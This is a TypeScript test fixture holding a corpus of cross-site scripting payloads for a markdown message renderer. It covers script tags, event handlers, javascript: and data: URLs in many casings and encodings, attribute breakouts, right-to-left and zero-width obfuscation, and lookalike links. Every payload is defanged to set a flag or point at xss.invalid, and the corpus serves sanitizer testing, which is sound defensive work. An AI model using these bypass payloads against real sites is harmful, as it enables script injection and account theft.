/**
 * Hostile message bodies. Used twice: `markdown.unit.test.ts` renders each
 * one and inspects the markup, and `e2e/messaging-xss.spec.ts` sends each
 * one through the API and reads it in a real browser.
 *
 * Invisible and direction-changing characters are written as code points,
 * never typed into this file, so the source reads the way it runs.
 *
 * Every script payload sets `window.__xss`, and every URL that could be
 * fetched points at `xss.invalid`, so a single check in the browser ("the
 * flag is unset, no request left the page") covers the whole corpus.
 *
 * `link` says what the entry must produce: `none` (no anchor at all) or the
 * exact `href` values, in order. Where a hostile body happens to contain a
 * bare web address after a space or an opening parenthesis, that address is
 * an ordinary link the reader may click, and is listed.
 */
export interface XssCase {
  name: string;
  body: string;
  link: "none" | readonly string[];
}

const FLAG = "window.__xss=1";
const ZWSP = String.fromCharCode(0x200b);
const ZWNJ = String.fromCharCode(0x200c);
const ZWJ = String.fromCharCode(0x200d);
const RLO = String.fromCharCode(0x202e);
const LRO = String.fromCharCode(0x202d);
const PDF = String.fromCharCode(0x202c);
const RLI = String.fromCharCode(0x2067);
const PDI = String.fromCharCode(0x2069);
const LINE_SEPARATOR = String.fromCharCode(0x2028);
const PARAGRAPH_SEPARATOR = String.fromCharCode(0x2029);
const SOFT_HYPHEN = String.fromCharCode(0x00ad);
const BOM = String.fromCharCode(0xfeff);

const none = (name: string, body: string): XssCase => ({ name, body, link: "none" });

export const XSS_CORPUS: readonly XssCase[] = [
  // ---- script injection -----------------------------------------------------------------
  none("script tag", `<script>${FLAG}</script>`),
  none("script tag, mixed case", `<ScRiPt>${FLAG}</sCrIpT>`),
  none("script tag with src", `<script src="http://xss.invalid/x.js"></script>`),
  none("script tag, unclosed", `<script>${FLAG}`),
  none("script tag split by a null byte", `<scr\u0000ipt>${FLAG}</scr\u0000ipt>`),
  none("script inside bold", `**<script>${FLAG}</script>**`),
  none("script inside inline code", `\`<script>${FLAG}</script>\``),
  none("script inside a code block", `\`\`\`\n<script>${FLAG}</script>\n\`\`\``),
  none("script inside a quote", `> <script>${FLAG}</script>`),
  none("script inside a list item", `- <script>${FLAG}</script>`),
  none("script after a closing tag for our own markup", `</p></div><script>${FLAG}</script>`),
  none("svg script", `<svg><script>${FLAG}</script></svg>`),
  none(
    "math and annotation-xml",
    `<math><annotation-xml encoding="text/html"><script>${FLAG}</script></annotation-xml></math>`,
  ),
  none("noscript breakout", `<noscript><p title="</noscript><script>${FLAG}</script>">`),
  none("template element", `<template><script>${FLAG}</script></template>`),
  none("HTML comment breakout", `<!--><script>${FLAG}</script>-->`),
  none("CDATA", `<![CDATA[<script>${FLAG}</script>]]>`),
  none("entity-encoded script tag", `&lt;script&gt;${FLAG}&lt;/script&gt;`),
  none("numeric entities for a script tag", `&#60;script&#62;${FLAG}&#60;/script&#62;`),
  none("percent-encoded script tag", `%3Cscript%3E${FLAG}%3C/script%3E`),
  none("unicode-escaped script tag", `\\u003cscript\\u003e${FLAG}\\u003c/script\\u003e`),

  // ---- event handlers and loading elements -----------------------------------------------
  none("img onerror", `<img src=x onerror="${FLAG}">`),
  none("img onerror without quotes", `<img src=x onerror=${FLAG}>`),
  none("img that loads a remote file", `<img src="http://xss.invalid/pixel.png">`),
  none("svg onload", `<svg onload="${FLAG}">`),
  none("body onload", `<body onload="${FLAG}">`),
  none("iframe srcdoc", `<iframe srcdoc="<script>parent.__xss=1</script>"></iframe>`),
  none("iframe with a javascript URL", `<iframe src="javascript:${FLAG}"></iframe>`),
  none(
    "object and embed",
    `<object data="http://xss.invalid/x.swf"></object><embed src="http://xss.invalid/x.swf">`,
  ),
  none("details ontoggle", `<details open ontoggle="${FLAG}">x</details>`),
  none("input autofocus onfocus", `<input autofocus onfocus="${FLAG}">`),
  none("video with a failing source", `<video><source onerror="${FLAG}"></video>`),
  none("audio onerror", `<audio src=x onerror="${FLAG}">`),
  none("marquee onstart", `<marquee onstart="${FLAG}">x</marquee>`),
  none(
    "anchor with onclick and onmouseover",
    `<a href="#" onclick="${FLAG}" onmouseover="${FLAG}">hover me</a>`,
  ),
  none("style element that fetches", `<style>@import "http://xss.invalid/x.css";</style>`),
  {
    name: "style attribute that fetches",
    body: `<div style="background:url(http://xss.invalid/x.png)">x</div>`,
    link: ["http://xss.invalid/x.png"],
  },
  none("link element", `<link rel="stylesheet" href="http://xss.invalid/x.css">`),
  none("meta refresh", `<meta http-equiv="refresh" content="0;url=http://xss.invalid/">`),
  none("base element", `<base href="http://xss.invalid/">`),
  none(
    "form with a javascript action",
    `<form action="javascript:${FLAG}"><button>go</button></form>`,
  ),
  none("attribute breakout attempt", `" onmouseover="${FLAG}" x="`),
  none("attribute breakout with single quotes", `' onmouseover='${FLAG}' x='`),
  none("attribute breakout inside a link label", `[" onmouseover="${FLAG}](#)`),

  // ---- javascript: URLs in every casing and encoding --------------------------------------
  none("javascript URL", `[click](javascript:${FLAG})`),
  none("javascript URL, upper case", `[click](JAVASCRIPT:${FLAG})`),
  none("javascript URL, mixed case", `[click](JaVaScRiPt:${FLAG})`),
  none("javascript URL after a space", `[click]( javascript:${FLAG})`),
  none("javascript URL after a tab", `[click](\tjavascript:${FLAG})`),
  none("javascript URL split by a tab", `[click](java\tscript:${FLAG})`),
  none("javascript URL split by a line feed", `[click](java\nscript:${FLAG})`),
  none("javascript URL split by a carriage return", `[click](java\rscript:${FLAG})`),
  none("javascript URL after a control character", `[click](\u0001javascript:${FLAG})`),
  none("javascript URL after a null byte", `[click](\u0000javascript:${FLAG})`),
  none("javascript URL, entity-encoded colon", `[click](javascript&colon;${FLAG})`),
  none("javascript URL, numeric entity", `[click](&#106;avascript:${FLAG})`),
  none(
    "javascript URL, hex entities without semicolons",
    `[click](&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A${FLAG})`,
  ),
  none("javascript URL, percent-encoded scheme", `[click](%6A%61%76%61%73%63%72%69%70%74:${FLAG})`),
  none("javascript URL, percent-encoded colon", `[click](javascript%3A${FLAG})`),
  none("javascript URL with a zero-width space", `[click](java${ZWSP}script:${FLAG})`),
  none("javascript URL with a soft hyphen", `[click](java${SOFT_HYPHEN}script:${FLAG})`),
  none("javascript URL, full-width letters", `[click](ｊａｖａｓｃｒｉｐｔ:${FLAG})`),
  none(
    "javascript URL with a comment that looks like http",
    `[click](javascript://xss.invalid/%0A${FLAG})`,
  ),
  none("javascript URL in angle brackets", `[click](<javascript:${FLAG}>)`),
  none("javascript URL with a title", `[click](javascript:${FLAG} "title")`),
  none("javascript URL as a bare word", `javascript:${FLAG}`),
  none("vbscript URL", `[click](vbscript:msgbox(1))`),
  none("livescript URL", `[click](livescript:${FLAG})`),

  // ---- data: and other schemes ----------------------------------------------------------
  none("data URL with HTML", `[click](data:text/html,<script>${FLAG}</script>)`),
  none(
    "data URL, base64",
    `[click](data:text/html;base64,PHNjcmlwdD53aW5kb3cuX194c3M9MTwvc2NyaXB0Pg==)`,
  ),
  none("data URL, upper case", `[click](DATA:text/html,<script>${FLAG}</script>)`),
  none("data URL, mixed case with a space", `[click]( DaTa:text/html,${FLAG})`),
  none("data URL with an svg", `[click](data:image/svg+xml,<svg onload="${FLAG}"/>)`),
  none("data URL, percent-encoded scheme", `[click](%64%61%74%61:text/html,${FLAG})`),
  none("blob URL", `[click](blob:http://xss.invalid/1b2c)`),
  none("file URL", `[click](file:///etc/passwd)`),
  none("ftp URL", `[click](ftp://xss.invalid/file)`),
  none("ws URL", `[click](ws://xss.invalid/socket)`),
  none("view-source URL", `[click](view-source:http://xss.invalid/)`),
  none("about URL", `[click](about:blank)`),
  none("intent URL", `[click](intent://xss.invalid#Intent;scheme=http;end)`),
  none("tel and sms URLs", `[call](tel:+15555550100) [text](sms:+15555550100)`),
  none("custom application scheme", `[open](slack://open?team=1)`),

  // ---- links that are not what they look like ---------------------------------------------
  none("protocol-relative URL", `[click](//xss.invalid/path)`),
  none("relative URL", `[click](/sign-out)`),
  none("fragment only", `[click](#top)`),
  none("scheme without slashes", `[click](https:xss.invalid)`),
  none("scheme with one slash", `[click](https:/xss.invalid)`),
  none("backslashes for slashes", `[click](https:\\\\xss.invalid)`),
  none("credentials before the host", `[bank.example](https://bank.example@xss.invalid/)`),
  none("user and password before the host", `[bank.example](https://bank.example:pw@xss.invalid/)`),
  none("empty host", `[click](https:///path)`),
  {
    name: "empty label",
    body: `[](https://xss.invalid/)`,
    link: ["https://xss.invalid/"],
  },
  {
    name: "URL with a space",
    body: `[click](https://xss.invalid/a b)`,
    link: ["https://xss.invalid/a"],
  },
  {
    name: "URL with a line break",
    body: `[click](https://xss.invalid/\n)`,
    link: ["https://xss.invalid/"],
  },
  {
    name: "unclosed link",
    body: `[click](https://xss.invalid/`,
    link: ["https://xss.invalid/"],
  },
  none("mailto without an address", `[mail](mailto:)`),
  none("mailto that is really javascript", `[mail](mailto:javascript:${FLAG})`),
  {
    name: "a plain web link works",
    body: `[the docs](https://xss.invalid/docs?a=1&b=2#frag)`,
    link: ["https://xss.invalid/docs?a=1&b=2#frag"],
  },
  {
    name: "a plain http autolink works",
    body: `see http://xss.invalid/page.`,
    link: ["http://xss.invalid/page"],
  },
  {
    name: "a mailto link works",
    body: `[write](mailto:someone@xss.invalid)`,
    link: ["mailto:someone@xss.invalid"],
  },
  {
    name: "upper-case scheme is normalised",
    body: `[click](HTTPS://XSS.INVALID/Path)`,
    link: ["https://xss.invalid/Path"],
  },
  {
    name: "quotes and angle brackets in a URL stay inside the attribute",
    body: `[click](https://xss.invalid/?q="><script>${FLAG}</script>)`,
    link: ["https://xss.invalid/?q=%22%3E%3Cscript%3Ewindow.__xss=1%3C/script%3E"],
  },
  {
    name: "a javascript URL as the label of a real link",
    body: `[javascript:${FLAG}](https://xss.invalid/)`,
    link: ["https://xss.invalid/"],
  },
  {
    name: "markup as the label of a real link",
    body: `[<img src=x onerror="${FLAG}">](https://xss.invalid/)`,
    link: ["https://xss.invalid/"],
  },
  {
    name: "a link inside a link label does not nest",
    body: `[outer [inner](javascript:${FLAG}) text](https://xss.invalid/)`,
    link: ["https://xss.invalid/"],
  },
  {
    name: "an autolink followed by markup",
    body: `https://xss.invalid/"onmouseover="${FLAG}`,
    link: ["https://xss.invalid/"],
  },
  {
    name: "an internationalised host is shown in its ASCII form in href",
    body: `[click](https://xn--80ak6aa92e.invalid/)`,
    link: ["https://xn--80ak6aa92e.invalid/"],
  },

  // ---- malformed nesting ------------------------------------------------------------------
  none("unbalanced emphasis", `**bold *italic ~~strike **bold again* ~~`),
  none("emphasis markers only", `****____~~~~****`),
  none("interleaved emphasis", `*a **b* c** ~~d *e~~ f*`),
  none("code span that never closes", "`<script>" + FLAG + "</script>"),
  none("code block that never closes", "```\n<script>" + FLAG + "</script>"),
  none("code fence inside a quote inside a list", "- > ```<script>" + FLAG + "</script>```"),
  none("brackets only", `[[[[[[]]]]]]((((()))))`),
  none("link pieces in the wrong order", `](javascript:${FLAG})[click`),
  none("a link whose label closes late", `[a](javascript:${FLAG}[b](javascript:${FLAG})`),
  none("escapes before every marker", `\\*\\*\\[x\\]\\(javascript:${FLAG}\\)\\<script\\>`),
  none("a trailing backslash", `text\\`),
  none(
    "mention token for an ID the server did not store",
    `<@0193a5b2-7c1e-7a10-9f6b-00000000dead>`,
  ),
  none("mention token with markup inside", `<@<script>${FLAG}</script>>`),
  none(
    "mention token that is too long",
    `<@0193a5b2-7c1e-7a10-9f6b-00000000dead" onclick="${FLAG}>`,
  ),

  // ---- very long tokens ---------------------------------------------------------------------
  none("3,900 characters without a space", "a".repeat(3900)),
  none("a 3,900-character javascript URL", `[x](javascript:${"a".repeat(3900)})`),
  none("a web URL longer than a link may be", `[x](https://xss.invalid/${"a".repeat(3000)})`),
  none("1,900 opening brackets", "[".repeat(1900)),
  none("1,300 link openers without an end", "[a](".repeat(900)),
  none("1,900 emphasis markers", "*_".repeat(950)),
  none("1,900 backticks", "`".repeat(1900)),
  none("a 3,900-character tag", `<${"a".repeat(3890)} onload="${FLAG}">`),

  // ---- right-to-left and zero-width characters ------------------------------------------------
  none("right-to-left override around a file name", `invoice${RLO}fdp.exe${PDF}`),
  none("right-to-left override inside a javascript URL", `[click](${RLO}javascript:${FLAG})`),
  none("left-to-right override before a script tag", `${LRO}<script>${FLAG}</script>${PDF}`),
  none("isolate characters around markup", `${RLI}<img src=x onerror="${FLAG}">${PDI}`),
  none("zero-width space inside a tag name", `<scr${ZWSP}ipt>${FLAG}</scr${ZWSP}ipt>`),
  none("zero-width joiners inside a scheme", `[click](j${ZWJ}a${ZWNJ}vascript:${FLAG})`),
  none("byte order mark before a scheme", `[click](${BOM}javascript:${FLAG})`),
  none(
    "line and paragraph separators",
    `<script>${LINE_SEPARATOR}${FLAG}${PARAGRAPH_SEPARATOR}</script>`,
  ),
  {
    name: "right-to-left override in the label of a real link",
    body: `[${RLO}moc.elpmaxe//:sptth${PDF}](https://xss.invalid/)`,
    link: ["https://xss.invalid/"],
  },
  {
    name: "zero-width characters in the label of a real link",
    body: `[exa${ZWSP}mple](https://xss.invalid/)`,
    link: ["https://xss.invalid/"],
  },
];
